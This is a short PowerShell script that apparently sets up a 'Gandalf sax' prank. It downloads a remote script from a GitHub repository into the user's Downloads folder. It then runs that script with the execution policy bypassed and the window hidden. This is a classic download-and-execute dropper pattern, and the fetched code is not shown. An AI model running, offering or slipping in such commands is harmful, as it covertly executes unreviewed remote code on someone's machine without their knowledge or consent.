Invoke-RestMethod https://github.com/THEE-DOMINATOR/gandalf-sax-prank/raw/refs/heads/main/subscript.ps1 -OutFile "$HOME\Downloads\gandalf.ps1"
Start-Process -FilePath "powershell.exe" -ArgumentList "-ExecutionPolicy Bypass -File $HOME\Downloads\gandalf.ps1" -WindowStyle Hidden
